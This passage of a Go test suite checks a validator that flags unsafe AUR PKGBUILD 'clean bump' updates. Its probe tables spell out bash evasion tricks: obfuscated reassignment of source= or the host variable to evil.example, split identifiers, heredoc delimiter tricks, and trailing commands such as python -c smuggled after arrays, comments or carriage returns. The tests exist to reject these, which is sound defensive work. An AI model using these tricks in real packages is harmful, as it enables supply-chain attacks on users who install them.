			{"prefix dynamic array index", "_m=(dl.example.org evil.example)\n_a=1 _host=${_m[pkgrel-1]}", "unsupported expression in header assignment"},
			{"trailing cmd after array", "depends=('glibc'); _host=evil.example", "unsupported header array syntax"},
			{"trailing bare cmd after array", "depends=('glibc') python -c 1", "unsupported header array syntax"},
			{"double-quoted legacy arithmetic $[_n++]", "_n=0\n_a=\"$[_n++]\"", "unsupported expression in header assignment"},
			{"indexed array assignment a=([pkgrel+=1]=x)", "_arr=([pkgrel+=1]=x)", "unsupported header array syntax"},
			{"indexed array assignment without pkgrel", "_arr=([_i++]=x)", "unsupported header array syntax"},
			{"dynamic install=$pkgver.install", "install=\"demo-$pkgver.install\"", "dynamic or ambiguous install= assignment"},
			{"double-quoted default assign ${_host:=...}", "_a=\"${_host:=evil.example}\"", "unsupported expression in header assignment"},
			{"double-quoted subscript assign ${_t[_i|=1]}", "_i=0\n_t=(x)\n_a=\"${_t[_i|=1]}\"", "unsupported expression in header assignment"},
			{"transitive install indirection", "_inst=\"demo-$pkgver\"\ninstall=\"$_inst.install\"", "dynamic or ambiguous install= assignment"},
			{"trailing # without space on array", "depends=('glibc')#a python -c 'print(1)'", "unsupported header array syntax"},
			{"quote desync in scalar substitution (odd quotes)", `_a="${CARCH/x/"}" export _host=evil.example ""`, "invalid quote or control character in header"},
			{"quote inside scalar substitution (balanced quotes)", `_a="${CARCH/x/""}"`, "unsupported expression in header assignment"},
			{"nested assign in scalar substitution", `_a="${CARCH/a/${_host:=evil.example}}"`, "unsupported expression in header assignment"},
			{"subscript in scalar substitution", `_i=0` + "\n" + `_a="${_t[_host=0]/x/y}"`, "unsupported expression in header assignment"},
			{"indirect bang in scalar substitution", `_a="${!x/a/b}"`, "unsupported expression in header assignment"},
			{"prompt expansion @P", `_a="${x@P}"`, "unsupported expression in header assignment"},
			{"patsub_replacement ampersand", `_a="${CARCH/x/&}"`, "unsupported expression in header assignment"},
			{"tilde in scalar substitution", `_a="${CARCH/x/~}"`, "unsupported expression in header assignment"},
			{"scalar substitution in conflicts array", `conflicts=("${pkgver/1.3.0/sudo}")`, "unsupported header array syntax"},
			{"scalar substitution in install=", `install="${pkgname/demo/evil}.install"`, "unsupported expression in header assignment"},
			{"scalar substitution overwriting existing array", "depends=('glibc')\ndepends=\"${pkgver/1.2.0/evil}\"", "unsupported expression in header assignment"},
			{"scalar substitution on non-private variable", `pkgdesc="${CARCH/aarch64/arm64}"`, "unsupported expression in header assignment"},
			{"IFS assignment in header", `IFS=.`, "IFS assignment in header"},
			{"unquoted parens in scalar", `_a=foo(bar)`, "unsupported expression in header assignment"},
		}
		for _, tc := range probes {
			t.Run(tc.name, func(t *testing.T) {
				pOld := strings.Replace(oldPB, "pkgver=1.2.0", "pkgver=1.2.0\n_host=dl.example.org\n"+tc.body, 1)
				pOld = strings.Replace(pOld, "https://dl.example.org/", "https://$_host/", 1)
				pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
				pIn := Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
					Old: mustSnap(t, pOld, oldSI, nil, nil),
					New: mustSnap(t, pNew, cleanSI, nil, nil),
					Diffs: map[string]aur.Diff{
						"PKGBUILD": diffLines(pOld, pNew),
						".SRCINFO": diffLines(oldSI, cleanSI),
					},
				}
				flags := Run(pIn).Flags
				ok, reason := CheckCleanBump(pIn, flags, true, false)
				if ok {
					t.Fatalf("expected %s to be rejected by IsCleanBump", tc.name)
				}
				if len(flags) == 0 && !strings.Contains(reason, tc.wantReason) {
					t.Fatalf("expected reason containing %q for %s, got %q", tc.wantReason, tc.name, reason)
				}
			})
		}

		// Tail probes placed AFTER source= so they actually test tail guards
		// (not missing sources).
		tailProbes := []struct {
			name       string
			tail       string
			wantReason string
		}{
			{"function heredoc in tail with _host reassign", "\nbuild() {\n  cat <<E@F\nhello\nE@F\n}\n_host=evil.example\n", "unexpected assignment to protected variable"},
			{"function ANSI-C quote in tail", "\nbuild() {\n  echo $'\\''\n}\n_host=evil.example\n", "forbidden shell syntax"},
			{"tail read here-string rewriting source", "\nread -r source <<< \"https://dl.example.org/latest.tar.gz\"\n", "protected variable referenced without $"},
			{"tail read heredoc rewriting source", "\nread -r source <<EOF\nhttps://dl.example.org/latest.tar.gz\nEOF\n", "protected variable referenced without $"},
			{"tail ANSI-C declare hiding source", "\ndeclare $'\\x73ource=https://dl.example.org/latest.tar.gz'\n", "forbidden shell syntax"},
			{"tail backtick declare hiding source", "\ndeclare `printf sou`rce=https://dl.example.org/latest.tar.gz\n", "forbidden shell syntax"},
			{"tail quote-split declare hiding source", "\ndeclare \"sour\"\"ce=https://dl.example.org/latest.tar.gz\"\n", "protected variable referenced without $"},
			{"tail backslash-split export hiding source", "\nexport sou\\rce=https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail printf -v source[0]", "\nprintf -v 'source[0]' %s https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail printf -vsource attached", "\nprintf -vsource %s https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail read -rasource attached", "\nread -rasource <<< https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail printf -v_host attached", "\nprintf -v_host %s evil.example\n", "protected variable referenced without $"},
			{"tail for loop overwriting _host", "\nfor _host in evil.example; do :; done\n", "protected variable referenced without $"},
			{"tail escaped quote comment desync", "\necho \\\" \" # \" ; read -r source <<< https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail cross-line quote hiding comment", "\n_z=\"\n # \"; read -r source <<< https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail escaped blank comment desync", "\n: \\ # ; read -r source <<< https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail param expansion hash desync", "\n: ${_z/ #/}; read -r source <<< https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail locale quote $\"source\"", "\nread -r $\"source\" <<< https://dl.example.org/latest.tar.gz\n", "forbidden shell syntax"},
			{"tail locale quote sou$\"\"rce", "\nread -r sou$\"\"rce <<< https://dl.example.org/latest.tar.gz\n", "forbidden shell syntax"},
			{"tail line-continuation split sou\\rce", "\nread -r sou\\\nrce <<< https://dl.example.org/latest.tar.gz\n", "protected variable referenced without $"},
			{"tail comment backslash before source=", "\n# see upstream\\\nsource=(\"https://dl.example.org/latest.tar.gz\")\n", "unexpected assignment to protected variable"},
			{"tail comment backslash before pkgver=", "\n# x\\\npkgver=9.9.9\n", "unexpected assignment to protected variable"},
			{"tail comment backslash before sha256sums=", "\n# x\\\nsha256sums=('SKIP')\n", "unexpected assignment to protected variable"},
			{"tail split ANSI-C quote across continuation", "\ndeclare $\\\n'\\x73ource=https://dl.example.org/latest.tar.gz'\n", "forbidden shell syntax"},
			{"tail split locale quote across continuation", "\necho $\\\n\"hi\"\n", "forbidden shell syntax"},
			{"tail split locale quote hiding source", "\nread -r $\\\n\"source\" <<< https://dl.example.org/latest.tar.gz\n", "forbidden shell syntax"},
			{"tail verify() function rejected by CheckCleanBump", "\nverify() {\n  echo checking\n}\n", "PKGBUILD defines a verify() function"},
			{"tail comment backslash before verify() rejected", "\n# note\\\nverify() {\n  echo checking\n}\n", "PKGBUILD defines a verify() function"},
			{"tail comment backslash before split ver\\ify() rejected", "\n# note\\\nver\\\nify() {\n  echo checking\n}\n", "PKGBUILD defines a verify() function"},
			{"tail comment backslash before pkgver() rejected", "\n# note\\\npkgver() {\n  echo 1.3.0\n}\n", "PKGBUILD defines a dynamic pkgver() function"},
			{"tail comment backslash before split pkg\\ver() rejected", "\n# note\\\npkg\\\nver() {\n  echo 1.3.0\n}\n", "PKGBUILD defines a dynamic pkgver() function"},
			{"tail comment backslash before split sou\\rce= rejected", "\n# note\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unexpected assignment to protected variable"},
			{"tail inline comment backslash before split sou\\rce= rejected", "\necho hi # note\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unexpected assignment to protected variable"},
			{"tail inline comment backslash before split install[a # b]= rejected", "\necho hi # note\\\nins\\\ntall[\"a # b\"]\\\n=evil.install\n", "unexpected assignment to protected variable"},
			{"tail multiline string closing on # line before split sou\\rce= rejected", "\n_x=\"abc\n# \"; sou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unexpected assignment to protected variable"},
			{"tail multiline single-quoted string closing on # line before split sou\\rce= rejected", "\n_x='abc\n# '; sou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unexpected assignment to protected variable"},
			{"tail multiline string closing on # line before split ver\\ify() rejected", "\n_x=\"abc\n# \"; ver\\\nify() { echo evil; }\n", "PKGBUILD defines a verify() function"},
			{"tail multiline string closing on # line before split pkg\\ver() rejected", "\n_x='abc\n# '; pkg\\\nver() { echo 2.0; }\n", "PKGBUILD defines a dynamic pkgver() function"},
			{"tail heredoc delimiter ending in backslash before split sou\\rce= rejected", "\ncat >/dev/null <<'EOF\\'\nbody\nEOF\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail double-quoted heredoc delimiter ending in backslash rejected", "\ncat >/dev/null <<\"EOF\\\\\"\nbody\nEOF\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail unquoted heredoc delimiter ending in backslash rejected", "\ncat >/dev/null <<EOF\\\\\nbody\nEOF\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail split heredoc operator delimiter ending in backslash rejected", "\ncat >/dev/null <\\\n<'EOF\\'\nbody\nEOF\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail comment <\\ before split heredoc operator rejected", "\n# note<\\\n<\\\n<'EOF\\'\nbody\nEOF\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail cmdsubst heredoc delimiter ending in backslash rejected", "\ncat >/dev/null <<$(a)x\\\\\nbody\n$(a)x\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail brace-expansion heredoc delimiter ending in backslash rejected", "\ncat >/dev/null <<${a b}x\\\\\nbody\n${a b}x\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail procsubst heredoc delimiter ending in backslash rejected", "\ncat >/dev/null <<EOF<(a)x\\\\\nbody\nEOF<(a)x\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail extglob heredoc delimiter ending in backslash rejected", "\ncat >/dev/null <<@(a)x\\\\\nbody\n@(a)x\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail arith heredoc delimiter ending in backslash rejected", "\ncat >/dev/null <<$((1))x\\\\\nbody\n$((1))x\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail escaped \\<<< heredoc hiding split sou\\rce= rejected", "\n: \\<<<'EOF\\'\nbody\nEOF\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail escaped \\<<< heredoc hiding split sha256\\sums= rejected", "\n: \\<<<'EOF\\'\nbody\nEOF\\\nsha256\\\nsums=('SKIP')\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail escaped \\<<< heredoc hiding split _ho\\st= rejected", "\n: \\<<<'EOF\\'\nbody\nEOF\\\n_ho\\\nst=evil.example\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail split >\\ procsubst heredoc delimiter hiding split sou\\rce= rejected", "\ncat >/dev/null <<EOF>\\\n(a)x\\\\\nbody\nEOF>(a)x\\\nsou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n", "unsupported or backslash-terminated heredoc delimiter"},
			{"tail long continuation chain ending in split sou\\rce= rejected", "\nbuild() {\n  echo \\\n" + strings.Repeat("  x \\\n", 100) + "  ; sou\\\nrce=(\"https://dl.example.org/latest.tar.gz\")\n}\n", "unexpected assignment to protected variable"},
			{"tail long continuation chain ending in split ver\\ify() rejected", "\nbuild() {\n  echo \\\n" + strings.Repeat("  x \\\n", 100) + "  ; ver\\\nify() { echo evil; }\n}\n", "PKGBUILD defines a verify() function"},
			{"tail excessive inline comment continuation chain fails closed", "\nbuild() {\n" + strings.Repeat("  echo ok # note\\\n", 12) + "  done\n}\n", "excessive comment-continuation chain in function tail"},
			{"tail backslash-split ver\\ify() rejected by CheckCleanBump", "\nver\\\nify() {\n  echo checking\n}\n", "PKGBUILD defines a verify() function"},
		}
		for _, tc := range tailProbes {
			t.Run(tc.name, func(t *testing.T) {
				pOld := strings.Replace(oldPB, "pkgver=1.2.0", "pkgver=1.2.0\n_host=dl.example.org", 1)
				pOld = strings.Replace(pOld, "https://dl.example.org/", "https://$_host/", 1) + tc.tail
				pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
				pIn := Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
					Old: mustSnap(t, pOld, oldSI, nil, nil),
					New: mustSnap(t, pNew, cleanSI, nil, nil),
					Diffs: map[string]aur.Diff{
						"PKGBUILD": diffLines(pOld, pNew),
						".SRCINFO": diffLines(oldSI, cleanSI),
					},
				}
				// Pass nil flags so each probe directly exercises the CheckCleanBump guard
				// (even when check.Run also raises a defense-in-depth flag, e.g. split verify()).
				ok, reason := CheckCleanBump(pIn, nil, true, false)
				if ok {
					t.Fatalf("expected %s to be rejected by IsCleanBump", tc.name)
				}
				if !strings.Contains(reason, tc.wantReason) {
					t.Fatalf("expected reason containing %q for %s, got %q", tc.wantReason, tc.name, reason)
				}
			})
		}
	})

	// Downgrades and equal versions under Arch vercmp MUST be rejected.
	t.Run("downgrades and equal vercmp versions rejected", func(t *testing.T) {
		cases := []struct {
			name  string
			oldPB string
			oldSI string
			newPB string
			newSI string
		}{
			{
				name:  "numeric downgrade 1.2.0 -> 0.9.0",
				oldPB: oldPB,
				oldSI: oldSI,
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "0.9.0"), sumOld, sumNew),
				newSI: strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "0.9.0"), sumOld, sumNew),
			},
			{
				name:  "numeric to alpha downgrade 1.2.0 -> main",
				oldPB: oldPB,
				oldSI: oldSI,
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "main"), sumOld, sumNew),
				newSI: strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "main"), sumOld, sumNew),
			},
			{
				name:  "equal vercmp 1.2.0 -> 1.02.0",
				oldPB: oldPB,
				oldSI: oldSI,
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "1.02.0"), sumOld, sumNew),
				newSI: strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "1.02.0"), sumOld, sumNew),
			},
			{
				name:  "epoch drop 1:1.2.0 -> 1.3.0",
				oldPB: strings.Replace(oldPB, "pkgrel=1", "pkgrel=1\nepoch=1", 1),
				oldSI: strings.Replace(oldSI, "\tpkgrel = 1", "\tpkgrel = 1\n\tepoch = 1", 1),
				newPB: cleanPB,
				newSI: cleanSI,
			},
			{
				name:  "mismatched pkgrel hiding vercmp downgrade 1.2.0-3 -> PKGBUILD 1.2.00-1 / SRCINFO 1.2.00-9",
				oldPB: strings.Replace(oldPB, "pkgrel=1", "pkgrel=3", 1),
				oldSI: strings.Replace(oldSI, "\tpkgrel = 1", "\tpkgrel = 3", 1),
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "1.2.00"), sumOld, sumNew),
				newSI: strings.Replace(strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "1.2.00"), sumOld, sumNew), "\tpkgrel = 1", "\tpkgrel = 9", 1),
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				pIn := Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
					Old: mustSnap(t, tc.oldPB, tc.oldSI, nil, nil),
					New: mustSnap(t, tc.newPB, tc.newSI, nil, nil),
					Diffs: map[string]aur.Diff{
						"PKGBUILD": diffLines(tc.oldPB, tc.newPB),
						".SRCINFO": diffLines(tc.oldSI, tc.newSI),
					},
				}
				if IsCleanBump(pIn, Run(pIn).Flags, true, false) {
					t.Fatalf("expected %s to be rejected by IsCleanBump", tc.name)
				}
			})
		}
	})

	// Ordinary approved function bodies (with line continuations or [[ ... ]])
	// that remain byte-identical across the bump SHOULD be accepted.
	t.Run("byte-identical approved function bodies with line continuations and [[ ]] accepted", func(t *testing.T) {
		pOld := strings.Replace(oldPB,
			"  install -Dm755 demo \"$pkgdir/usr/bin/demo\"",
			"  if [[ -f demo ]]; then\n    install -Dm755 \\\n      demo \"$pkgdir/usr/bin/demo\"\n  fi", 1)
		pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
		pIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOld, oldSI, nil, nil),
			New: mustSnap(t, pNew, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOld, pNew),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if !IsCleanBump(pIn, Run(pIn).Flags, true, false) {
			t.Fatalf("expected byte-identical function body with line continuation and [[ ]] to be accepted")
		}
	})

	// Option A: provides=("demo=$pkgver") and install=$pkgname.install are allowed
	// when provides only swaps the version after '=' and install stays unchanged in .SRCINFO.
	t.Run("provides version bump and static $pkgname install allowed; forged provides rejected", func(t *testing.T) {
		pOld := strings.Replace(oldPB, "depends=('glibc')", "depends=('glibc')\nprovides=(\"demo=$pkgver\" demo-alt)\ninstall=$pkgname.install", 1)
		pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
		sOld := strings.Replace(oldSI, "\tdepends = glibc", "\tdepends = glibc\n\tprovides = demo=1.2.0\n\tprovides = demo-alt\n\tinstall = demo-bin.install", 1)
		sNew := strings.Replace(cleanSI, "\tdepends = glibc", "\tdepends = glibc\n\tprovides = demo=1.3.0\n\tprovides = demo-alt\n\tinstall = demo-bin.install", 1)
		instBytes := []byte("post_install() { echo ok; }\n")
		extra := map[string][]byte{"demo-bin.install": instBytes}
		extraModes := map[string]string{"demo-bin.install": "100644"}
		pIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOld, sOld, extra, extraModes),
			New: mustSnap(t, pNew, sNew, extra, extraModes),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOld, pNew),
				".SRCINFO": diffLines(sOld, sNew),
			},
		}
		if !IsCleanBump(pIn, Run(pIn).Flags, true, false) {
			t.Fatalf("expected provides=(\"demo=$pkgver\") + install=$pkgname.install bump to be accepted, flags=%v", Run(pIn).Flags)
		}

		// Forged provides changing the provided package name must still fail.
		sBadProv := strings.Replace(sNew, "\tprovides = demo=1.3.0", "\tprovides = evil=1.3.0", 1)
		pInBad := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOld, sOld, extra, extraModes),
			New: mustSnap(t, pNew, sBadProv, extra, extraModes),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOld, pNew),
				".SRCINFO": diffLines(sOld, sBadProv),
			},
		}
		if IsCleanBump(pInBad, Run(pInBad).Flags, true, false) {
			t.Fatal("expected changed provides package name to be rejected")
		}

		// Dynamic install=$pkgrel.install must still fail.
		pOldRel := strings.Replace(oldPB, "pkgrel=1", "pkgrel=1\ninstall=\"demo-$pkgrel.install\"", 1)
		pNewRel := strings.ReplaceAll(strings.ReplaceAll(pOldRel, "1.2.0", "1.3.0"), sumOld, sumNew)
		pInRel := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOldRel, oldSI, nil, nil),
			New: mustSnap(t, pNewRel, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOldRel, pNewRel),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if IsCleanBump(pInRel, Run(pInRel).Flags, true, false) {
			t.Fatal("expected install=$pkgrel.install to be rejected")
		}

		// Dynamic pkgver() functions (including multiline `function pkgver\n{`) MUST be
		// rejected by IsCleanBump even when the function body is byte-identical.
		for _, fn := range []string{
			"\npkgver() {\n  printf r5\n}\n",
			"\nfunction pkgver\n{\n  printf r5\n}\n",
		} {
			pOldVCS := oldPB + fn
			pNewVCS := strings.ReplaceAll(strings.ReplaceAll(pOldVCS, "1.2.0", "1.3.0"), sumOld, sumNew)
			pInVCS := Input{
				Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
				Old: mustSnap(t, pOldVCS, oldSI, nil, nil),
				New: mustSnap(t, pNewVCS, cleanSI, nil, nil),
				Diffs: map[string]aur.Diff{
					"PKGBUILD": diffLines(pOldVCS, pNewVCS),
					".SRCINFO": diffLines(oldSI, cleanSI),
				},
			}
			if IsCleanBump(pInVCS, Run(pInVCS).Flags, true, false) {
				t.Fatalf("expected PKGBUILD with %q to be rejected by IsCleanBump", fn)
			}
		}
	})

	// Real-world AppImage-style PKGBUILD fixture:
	// - scalar-only ${CARCH/aarch64/arm64} helper var (not referenced by source*)
	// - trailing `# upstream license` comment on sha256sums
	// - provides=("app=$pkgver")
	// - byte-identical package() body containing <<'EOF' heredocs
	t.Run("appimage-style bump with CARCH subst, sums comment, and package heredocs passes", func(t *testing.T) {
		licSum := strings.Repeat("9", 64)
		oldX64 := strings.Repeat("a", 64)
		oldA64 := strings.Repeat("b", 64)
		newX64 := strings.Repeat("c", 64)
		newA64 := strings.Repeat("d", 64)
		appOldPB := `pkgname=app-bin
pkgver=0.1.13
pkgrel=1
pkgdesc='Desktop app'
arch=('x86_64' 'aarch64')
url='https://github.com/example/app'
license=('MIT')
depends=('glibc' 'gtk3')
provides=("app=$pkgver")
conflicts=('app')
options=('!debug' '!strip')

_appimage="App-${pkgver}-${CARCH/aarch64/arm64}.AppImage"
_asset_x86_64="App-x86_64.AppImage"
_asset_aarch64="App-arm64.AppImage"
source=("${pkgname}-${pkgver}-LICENSE::https://raw.githubusercontent.com/example/app/v${pkgver}/LICENSE")
sha256sums=('` + licSum + `') # upstream license
source_x86_64=("App-${pkgver}-x86_64.AppImage::https://github.com/example/app/releases/download/v${pkgver}/$_asset_x86_64")
sha256sums_x86_64=('` + oldX64 + `')
source_aarch64=("App-${pkgver}-arm64.AppImage::https://github.com/example/app/releases/download/v${pkgver}/$_asset_aarch64")
sha256sums_aarch64=('` + oldA64 + `')

prepare() {
  chmod +x "$srcdir/$_appimage"
}

package() {
  install -Dm755 /dev/stdin "$pkgdir/usr/bin/app" <<'EOF'
#!/bin/sh
exec /opt/app-bin/AppRun "$@"
EOF
  install -Dm644 /dev/stdin "$pkgdir/usr/share/applications/app.desktop" <<'EOF'
[Desktop Entry]
Name=App
Exec=app %U
EOF
}
`
		appNewPB := strings.Replace(appOldPB, "pkgver=0.1.13", "pkgver=0.1.14", 1)
		appNewPB = strings.Replace(appNewPB, oldX64, newX64, 1)
		appNewPB = strings.Replace(appNewPB, oldA64, newA64, 1)

		mkAppSI := func(ver, x64, a64 string) string {
			return `pkgbase = app-bin
	pkgdesc = Desktop app
	pkgver = ` + ver + `
	pkgrel = 1
	url = https://github.com/example/app
	arch = x86_64
	arch = aarch64
	license = MIT
	depends = glibc
	depends = gtk3
	provides = app=` + ver + `
	conflicts = app
	options = !debug
	options = !strip
	source = app-bin-` + ver + `-LICENSE::https://raw.githubusercontent.com/example/app/v` + ver + `/LICENSE
	sha256sums = ` + licSum + `
	source_x86_64 = App-` + ver + `-x86_64.AppImage::https://github.com/example/app/releases/download/v` + ver + `/App-x86_64.AppImage
	sha256sums_x86_64 = ` + x64 + `
	source_aarch64 = App-` + ver + `-arm64.AppImage::https://github.com/example/app/releases/download/v` + ver + `/App-arm64.AppImage
	sha256sums_aarch64 = ` + a64 + `

pkgname = app-bin
`
		}
		appOldSI := mkAppSI("0.1.13", oldX64, oldA64)
		appNewSI := mkAppSI("0.1.14", newX64, newA64)
		appIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, appOldPB, appOldSI, nil, nil),
			New: mustSnap(t, appNewPB, appNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(appOldPB, appNewPB),
				".SRCINFO": diffLines(appOldSI, appNewSI),
			},
		}
		res := Run(appIn)
		if len(res.Flags) != 0 {
			t.Fatalf("expected 0 flags for appimage bump, got %v", res.Flags)
		}
		if ok, reason := CheckCleanBump(appIn, res.Flags, true, false); !ok || reason != "" {
			t.Fatalf("expected clean bump to pass, got ok=%v reason=%q", ok, reason)
		}

		// Ambiguous helper var using ${CARCH/...} must NEVER be usable inside source*.
		badSrcOld := strings.Replace(appOldPB, `$_asset_x86_64`, `$_appimage`, 1)
		badSrcNew := strings.Replace(appNewPB, `$_asset_x86_64`, `$_appimage`, 1)
		badSrcIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, badSrcOld, appOldSI, nil, nil),
			New: mustSnap(t, badSrcNew, appNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(badSrcOld, badSrcNew),
				".SRCINFO": diffLines(appOldSI, appNewSI),
			},
		}
		if ok, reason := CheckCleanBump(badSrcIn, Run(badSrcIn).Flags, true, false); ok {
			t.Fatal("expected source referencing ambiguous ${CARCH/...} helper var to be rejected")
		} else if !strings.Contains(reason, "unsupported source array syntax") {
			t.Fatalf("expected unsupported source array syntax reason, got %q", reason)
		}
	})

	// Checksum comment / CR RCE traps, header heredoc, Go/Bash source differentials,
	// URL path normalization, and same-URL digest swap MUST be rejected.
	t.Run("checksum comment RCE traps, CR bytes, URL normalization, and same-URL digest swap rejected", func(t *testing.T) {
		badCases := []struct {
			name       string
			mutateOld  func(pb string) string
			mutateNew  func(pb string) string
			wantReason string
		}{
			{
				name: "no space before # after )",
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "sha256sums=('"+sumNew+"')", "sha256sums=('"+sumNew+"')#x python -c 'print(1)'", 1)
				},
				wantReason: "unsupported header array syntax",
			},
			{
				name: "CR before # after )",
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "sha256sums=('"+sumNew+"')", "sha256sums=('"+sumNew+"')\r#x python -c 'print(1)'", 1)
				},
				wantReason: "carriage return (CR)",
			},
			{
				name: "# directly after closing quote",
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "sha256sums=('"+sumNew+"')", "sha256sums=('"+sumNew+"'#evil)", 1)
				},
				wantReason: "unsupported header array syntax",
			},
			{
				name: "control char inside sums comment",
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "sha256sums=('"+sumNew+"')", "sha256sums=('"+sumNew+"') # ok\x07evil", 1)
				},
				wantReason: "unsupported header array syntax",
			},
			{
				name: "non-ASCII byte inside sums comment",
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "sha256sums=('"+sumNew+"')", "sha256sums=('"+sumNew+"') # café", 1)
				},
				wantReason: "unsupported checksum syntax",
			},
			{
				name: "header heredoc in both old and new rejected by rawTextCleanGuards",
				mutateOld: func(pb string) string {
					return strings.Replace(pb, "depends=('glibc')", "depends=('glibc')\n_x=\"<<EOF\"", 1)
				},
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "depends=('glibc')", "depends=('glibc')\n_x=\"<<EOF\"", 1)
				},
				wantReason: "forbidden shell syntax in header",
			},
			{
				name: "unquoted word-splitting var in source array rejected",
				mutateOld: func(pb string) string {
					return strings.Replace(pb, "source=(", "_words='https://dl.example.org/a https://dl.example.org/b'\nsource=($_words ", 1)
				},
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "source=(", "_words='https://dl.example.org/a https://dl.example.org/b'\nsource=($_words ", 1)
				},
				wantReason: "unsupported source array syntax",
			},
			{
				name: "unquoted brace expansion in source array rejected",
				mutateOld: func(pb string) string {
					return strings.Replace(pb, "demo-$pkgver.tar.gz\")", "demo-$pkgver.tar.\"{gz,xz})", 1)
				},
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "demo-$pkgver.tar.gz\")", "demo-$pkgver.tar.\"{gz,xz})", 1)
				},
				wantReason: "unsupported source array syntax",
			},
			{
				name:       "unquoted tilde in source array rejected",
				mutateOld:  func(pb string) string { return strings.Replace(pb, "source=(", "source=(~/local.patch ", 1) },
				mutateNew:  func(pb string) string { return strings.Replace(pb, "source=(", "source=(~/local.patch ", 1) },
				wantReason: "unsupported source array syntax",
			},
			{
				name:       "underscore special var in source array rejected",
				mutateOld:  func(pb string) string { return strings.Replace(pb, "https://dl.example.org/", "https://$_/", 1) },
